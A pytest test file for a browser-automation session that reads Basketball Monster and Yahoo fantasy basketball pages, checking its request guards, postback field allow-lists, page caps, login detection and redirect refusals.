BBM_DAILY = "https://basketballmonster.com/dailyprojections.aspx"
BBM_ROS = "https://basketballmonster.com/Projections.aspx"


def bbm_session(**kw) -> BrowserSession:
    kw.setdefault("daily_pages", 40)
    return BrowserSession("bbm", frozenset(), FAST, **kw)


@pytest.mark.parametrize(
    "kw", [{"daily_pages": None}, {"adds_mode": "live"}, {"adds_mode": "shadow"}]
)
def test_the_bbm_profile_needs_its_own_page_cap_and_never_an_adds_mode(kw):
    with pytest.raises(ValueError, match="bbm profile"):
        bbm_session(**kw)


def test_the_bbm_route_hook_lets_out_basketball_monster_reads_only():
    blocked = []
    session = bbm_session(on_block=lambda *b: blocked.append(b))
    assert route_once(session, _FakeRequest(BBM_DAILY)) == ["fallback"]
    assert route_once(session, _FakeRequest(TEAM_URL)) == ["abort:blockedbyclient"]
    [(method, url, reason, alarming)] = blocked
    assert (method, url, alarming) == ("GET", TEAM_URL, True)  # a top-frame load off BBM
    assert "foreign host" in reason


def test_the_bbm_route_hook_judges_a_postback_by_the_bbm_rules():
    session = bbm_session(on_block=lambda *b: None)
    body = urlencode([("__EVENTTARGET", "PlayerFilterControl"), ("__VIEWSTATE", "x")])
    ok = _FakeRequest(BBM_DAILY, "POST", post_data=body)
    assert route_once(session, ok) == ["fallback"]
    stray = _FakeRequest(BBM_DAILY, "POST", post_data=body + "&SaveButton=1")
    assert route_once(session, stray) == ["abort:blockedbyclient"]
    framed = _FakeRequest(BBM_DAILY, "POST", post_data=body, frame=SUBFRAME)
    assert route_once(session, framed) == ["abort:blockedbyclient"]


def test_a_bbm_session_never_lets_out_a_yahoo_write_whatever_is_armed():
    """No Yahoo grant reaches the bbm guard: an armed add page, a registered and loading
    add/drop, a lineup save, each still a foreign host; and it never registers one."""
    blocked = []
    session = bbm_session(on_block=lambda *b: blocked.append(b))
    session._armed_add_page = ADD_PAGE_URL
    session._armed_add_drop = session._loading_add_drop = PAIR
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["abort:blockedbyclient"]
    add_drop = _FakeRequest(ADD_POST_URL, "POST", post_data=ADD_DROP_BODY, headers=FORM_HEADERS)
    assert route_once(session, add_drop) == ["abort:blockedbyclient"]
    save = _FakeRequest(TEAM_URL, "POST", post_data="ret=sv", headers=FORM_HEADERS)
    assert route_once(session, save) == ["abort:blockedbyclient"]
    assert all("foreign host" in b[2] for b in blocked) and len(blocked) == 3
    with pytest.raises(ValueError, match="never adds or drops"):
        session.expect_add_drop("2902", ADD, DROP)


def test_a_yahoo_profile_never_lets_out_basketball_monster():
    blocked = []
    session = BrowserSession("roto", OWN, FAST, lambda *b: blocked.append(b))
    assert route_once(session, _FakeRequest(BBM_DAILY)) == ["abort:blockedbyclient"]
    assert "foreign host" in blocked[0][2]


def test_the_bbm_hop_guard_denies_a_hop_to_yahoo_and_lets_a_bbm_read_on():
    session = bbm_session()
    methods, _, blocked = pause(paused(TEAM_URL), session=session)
    assert methods == [FAIL] and "foreign host" in blocked[0][2]
    assert blocked[0][3] is True  # the top frame sent off Basketball Monster
    methods, sent, _ = pause(paused(BBM_ROS), session=bbm_session())
    assert methods == [CONTINUE] and sent == [("GET", BBM_ROS)]


def test_the_bbm_hop_guard_judges_a_first_request_and_a_preflight_by_the_bbm_rules():
    session = bbm_session()
    assert pause(first_request(BBM_DAILY), session=session)[0] == [CONTINUE]
    methods, _, blocked = pause(
        first_request(TEAM_URL, "OPTIONS", headers=PREFLIGHT, network_id="n9"), session=session
    )
    assert methods == [FAIL] and blocked[0][2].startswith("preflight: foreign host")


def test_a_bbm_chain_through_a_yahoo_page_fails_and_one_through_its_login_needs_login():
    with pytest.raises(FetchFailed, match="unsafe redirect"):
        bbm_session()._check_redirects(chain(("GET", BBM_DAILY), ("GET", TEAM_URL)))
    login = "https://basketballmonster.com/login.aspx?ReturnUrl=%2fdailyprojections.aspx"
    with pytest.raises(NeedsLogin, match="bbm needs login"):
        bbm_session()._check_redirects(chain(("GET", BBM_DAILY), ("GET", login)))
    bbm_session()._check_redirects(
        chain(("GET", "https://www.basketballmonster.com/"), ("GET", BBM_DAILY))
    )


@pytest.mark.parametrize(
    ("url", "page", "reason"),
    [
        ("https://basketballmonster.com/Login.aspx", "<p>sign in</p>", "redirected to login"),
        (BBM_DAILY, "<p>Projections are Available with a membership</p>", "logged out"),
        (BBM_DAILY, "<p>Please verify you are human</p>", "captcha"),
        (BBM_DAILY, "<table><th>Name</th></table>", None),
    ],
)
def test_a_bbm_page_tells_when_the_profile_is_logged_out(url, page, reason):
    problem = bbm_session()._auth_problem(url, page)
    assert (problem is None) if reason is None else (reason in problem)
    # the Yahoo profiles keep Yahoo's checks
    assert BrowserSession("roto", OWN, FAST)._auth_problem(TEAM_URL, page) == (
        "captcha" if reason == "captcha" else None
    )


def test_the_bbm_profile_spends_its_own_daily_page_cap():
    counts = InMemoryPageCounter()
    session = bbm_session(daily_pages=2, page_counter=counts)
    session._pace()
    session._last_load = None
    session._pace()
    session._last_load = None
    with pytest.raises(PageBudgetExceeded, match="bbm: daily page budget"):
        session._pace()
    assert counts("roto") == 1  # the Yahoo profiles count apart


class _PostbackPage:
    """The page and the load under ``postback``: records each script and navigation."""

    def __init__(self, session: BrowserSession, url: str, *, status=200, fail_on=None):
        self.url, self.status, self.fail_on = url, status, fail_on
        self.log: list = []
        session._page, session._load = self, self._load
        session.fetch = lambda url: (self.log.append(("fetch", url)), setattr(self, "url", url))

    def evaluate(self, script, arg):
        if self.fail_on is not None and arg == self.fail_on:
            raise PlaywrightError("value x not accepted by GAMEDATE")
        self.log.append((script, arg))

    @contextmanager
    def expect_navigation(self, wait_until):
        yield SimpleNamespace(value="response")
        self.log.append(("navigated", wait_until))

    def _load(self, url, navigate):
        self.log.append(("load", url, navigate()))
        return self.status, f"page {url}"


def test_postback_sets_only_the_asked_fields_and_posts_back_once():
    session = bbm_session()
    page = _PostbackPage(session, BBM_DAILY)
    select = {"GAMEDATE": "2026-11-25", "PlayerFilterControl": "AllPlayers"}
    assert session.postback(BBM_DAILY, "PlayerFilterControl", select) == f"page {BBM_DAILY}"
    assert page.log == [
        (session_mod.SET_POSTBACK_FIELD_JS, ["GAMEDATE", "2026-11-25"]),
        (session_mod.SET_POSTBACK_FIELD_JS, ["PlayerFilterControl", "AllPlayers"]),
        (session_mod.POSTBACK_JS, "PlayerFilterControl"),
        ("navigated", "domcontentloaded"),
        ("load", BBM_DAILY, "response"),
    ]


def test_postback_loads_the_page_first_when_the_browser_is_elsewhere():
    session = bbm_session()
    page = _PostbackPage(session, "about:blank")
    session.postback(BBM_ROS, "pageTitleRowLeague", {"pageTitleRowLeague": "703"})
    assert page.log[0] == ("fetch", BBM_ROS)


@pytest.mark.parametrize(
    ("target", "select", "why"),
    [
        ("DarkToggle", {}, "event target"),
        ("DateNextButton", {}, "event target"),  # a button, never fired by the session
        ("PlayerFilterControl", {"__EVENTARGUMENT": "x"}, "may not be set"),
        ("PlayerFilterControl", {"TeamFilterControl": "BOS"}, "may not be set"),
    ],
)
def test_postback_refuses_an_unapproved_target_or_field_before_touching_the_page(
    target, select, why
):
    session = bbm_session()
    page = _PostbackPage(session, BBM_DAILY)
    with pytest.raises(FetchFailed, match=why):
        session.postback(BBM_DAILY, target, select)
    assert page.log == []


def test_postback_is_the_bbm_profiles_only():
    with pytest.raises(ValueError, match="never posts back"):
        BrowserSession("roto", OWN, FAST).postback(BBM_DAILY, "PlayerFilterControl")


def test_postback_fails_when_the_page_refuses_a_value_or_answers_an_error():
    session = bbm_session()
    page = _PostbackPage(session, BBM_DAILY, fail_on=["GAMEDATE", "bad"])
    with pytest.raises(FetchFailed, match="postback field"):
        session.postback(BBM_DAILY, "PlayerFilterControl", {"GAMEDATE": "bad"})
    assert page.log == []  # nothing posted
    session = bbm_session()
    _PostbackPage(session, BBM_DAILY, status=500)
    with pytest.raises(FetchFailed, match="500"):
        session.postback(BBM_DAILY, "PlayerFilterControl")


BBM_FORM_PAGE = """<!doctype html><html><body>
<form id="form1" method="post" action="./dailyprojections.aspx">
<input type="hidden" name="__EVENTTARGET" value="">
<input type="hidden" name="__EVENTARGUMENT" value="">
<input type="hidden" name="__VIEWSTATE" value="X">
<input type="date" name="GAMEDATE" value="2026-11-25">
<select name="PlayerFilterControl" onchange="__doPostBack('PlayerFilterControl','')">
<option value="AvailableAndMyPlayers" selected>Top</option>
<option value="AllPlayers">All</option></select>
EXTRA
</form>
<script>
function __doPostBack(target, argument) {
  const form = document.getElementById('form1');
  form.__EVENTTARGET.value = target;
  form.__EVENTARGUMENT.value = argument;
  form.submit();
}
fetch('https://basketball.fantasysports.yahoo.com/nba/51006/9');
</script></body></html>"""


@pytest.mark.browser
def test_browser_a_bbm_postback_leaves_and_the_page_cannot_reach_yahoo(home, proxy):
    stub = Stub({BBM_DAILY: html(BBM_FORM_PAGE.replace("EXTRA", ""))})
    blocks: list = []
    with open_session(stub, proxy, blocks, account="bbm", daily_pages=10) as session:
        session.fetch(BBM_DAILY)
        session.postback(BBM_DAILY, "PlayerFilterControl", {"PlayerFilterControl": "AllPlayers"})
        pump_until(session, lambda: len(blocks) >= 2)
    [(url, body, _)] = stub.posts
    assert url == BBM_DAILY
    form = parse_qs(body, keep_blank_values=True)
    assert form["__EVENTTARGET"] == ["PlayerFilterControl"]
    assert form["PlayerFilterControl"] == ["AllPlayers"]
    assert form["GAMEDATE"] == ["2026-11-25"]  # posted as the page rendered it
    assert not any("yahoo" in s for s in stub.seen)  # the page's fetch never left
    assert {(m, u) for m, u, _ in blocks} >= {("GET", TEAM_URL)}


@pytest.mark.browser
def test_browser_a_bbm_postback_with_a_field_outside_the_list_never_leaves(home, proxy):
    extra = '<input type="hidden" name="SaveButton" value="Save">'
    stub = Stub({BBM_DAILY: html(BBM_FORM_PAGE.replace("EXTRA", extra))})
    blocks: list = []
    with open_session(stub, proxy, blocks, account="bbm", daily_pages=10) as session:
        session.fetch(BBM_DAILY)
        with pytest.raises(FetchFailed, match="blocked by guard"):
            session.postback(BBM_DAILY, "PlayerFilterControl")
    assert stub.posts == []
    assert any(m == "POST" and "savebutton" in reason for m, _, reason in blocks)


@pytest.mark.browser
def test_browser_a_bbm_session_opened_inside_the_roto_one_reads_with_its_own_guard(home, proxy):
    """A watch pass reads Basketball Monster inside the open roto session (#100): both
    run on the thread's one Playwright, each Chrome on its own profile and guard."""
    roto_page = TEAM_HTML.replace("</body>", f"<script>fetch('{BBM_DAILY}');</script></body>")
    roto_stub = Stub({TEAM_URL: html(roto_page)})
    bbm_stub = Stub({BBM_DAILY: html(BBM_FORM_PAGE.replace("EXTRA", ""))})
    roto_blocks: list = []
    bbm_blocks: list = []
    with open_session(roto_stub, proxy, roto_blocks, account="roto") as roto:
        roto_result = roto.fetch(TEAM_URL)
        pump_until(roto, lambda: roto_blocks)
        with open_session(bbm_stub, proxy, bbm_blocks, account="bbm", daily_pages=10) as bbm:
            bbm_result = bbm.fetch(BBM_DAILY)
            pump_until(bbm, lambda: bbm_blocks)
        again = roto.fetch(TEAM_URL)  # the outer session still reads once the inner closed
    assert 'name="6057"' in roto_result.html and 'name="6057"' in again.html
    assert 'id="form1"' in bbm_result.html
    # The Yahoo guard stopped the roto page's fetch to BBM; the bbm guard the BBM page's
    # fetch to Yahoo. Neither saw the other's requests.
    assert {(m, u) for m, u, _ in roto_blocks} == {("GET", BBM_DAILY)}
    assert {(m, u) for m, u, _ in bbm_blocks} == {("GET", TEAM_URL)}
    assert not any("basketballmonster" in s for s in roto_stub.seen)
    assert not any("yahoo" in s for s in bbm_stub.seen)


def test_a_bbm_load_of_a_logged_out_page_needs_login():
    session = bbm_session()
    response = chain(("GET", BBM_DAILY))
    response.url, response.status = BBM_DAILY, 200
    session._page = SimpleNamespace(
        url=BBM_DAILY,
        wait_for_load_state=lambda state: None,
        content=lambda: "<p>Projections are available with a membership</p>",
    )
    with pytest.raises(NeedsLogin, match="logged out of Basketball Monster"):
        session._load(BBM_DAILY, lambda: response)


# -- the classic standings view (#134) ------------------------------------------------

STANDINGS_VIEW = f"{BASE}/nba/51006/standings?opt_out=1"


@pytest.mark.parametrize(
    ("account", "request_", "sent"),
    [
        ("roto", _FakeRequest(STANDINGS_VIEW), ["fallback"]),
        ("h2h", _FakeRequest(STANDINGS_VIEW), ["abort:blockedbyclient"]),
        ("roto", _FakeRequest(STANDINGS_VIEW, frame=SUBFRAME), ["abort:blockedbyclient"]),
        ("roto", _FakeRequest(STANDINGS_VIEW, resource_type="xhr"), ["abort:blockedbyclient"]),
        ("roto", _FakeRequest(STANDINGS_VIEW + "&x=1"), ["abort:blockedbyclient"]),
    ],
    ids=["roto", "h2h", "iframe", "xhr", "other-query"],
)
def test_route_lets_the_standings_view_out_only_as_the_roto_pages_own_load(account, request_, sent):
    """#134: the route hook hands the guard the session's account and the frame, so the
    view leaves only as the roto session's top-frame document load; any other is refused
    and alarming."""
    blocked = []
    session = BrowserSession(account, OWN, FAST, lambda *b: blocked.append(b))
    assert route_once(session, request_) == sent
    assert [b[3] for b in blocked] == ([] if sent == ["fallback"] else [True])


def test_the_hop_guard_lets_the_standings_view_on_as_the_roto_pages_first_request():
    session = BrowserSession("roto", OWN, FAST)
    assert pause(first_request(STANDINGS_VIEW), session=session) == ([CONTINUE], [], [])
    other = BrowserSession("roto", OWN, FAST)
    assert pause(first_request(STANDINGS_VIEW, frame="IFRAME"), session=other)[0] == [FAIL]


@pytest.mark.parametrize(
    "event",
    [
        paused(STANDINGS_VIEW, network_id="n1"),  # a redirect to it
        paused(STANDINGS_VIEW, hop=False),  # unrouted
    ],
    ids=["redirect", "unrouted"],
)
def test_a_hop_to_the_standings_view_is_refused_and_alarming(event):
    """#134: no grant reaches a hop, so a redirect to the view, or an unrouted request for
    it, is refused as the action pattern it is, as a redirect to the add page is."""
    session = BrowserSession("roto", OWN, FAST)
    methods, _, blocked = pause(event, session=session)
    assert methods == [FAIL]
    assert [b[2:] for b in blocked] == [
        (
            f"{'redirect' if 'redirectedRequestId' in event else 'unrouted'}: "
            "action pattern 'opt_out'",
            True,
        )
    ]


def test_chromes_restart_of_the_standings_view_is_refused_as_a_hop():
    """#134: only the armed add page has a restart grant. Chrome sending the view again
    under its networkId (a Critical-CH answer) is judged as a hop and refused: the load
    fails closed with a guard alert rather than leave ungranted."""
    session = BrowserSession("roto", OWN, FAST)
    assert pause(first_request(STANDINGS_VIEW), session=session)[0] == [CONTINUE]
    methods, _, blocked = pause(restart(STANDINGS_VIEW), session=session)
    assert methods == [FAIL]
    assert [b[2] for b in blocked] == ["redirect: action pattern 'opt_out'"]


def test_the_chain_check_refuses_a_redirect_to_the_standings_view():
    session = BrowserSession("roto", OWN, FAST)
    with pytest.raises(FetchFailed) as info:
        session._check_redirects(get_chain(f"{BASE}/nba/51006/standings", STANDINGS_VIEW))
    assert info.value.status_or_reason == UNSAFE_REDIRECT
    session._check_redirects(get_chain(STANDINGS_VIEW))  # the view itself, no hop: passes
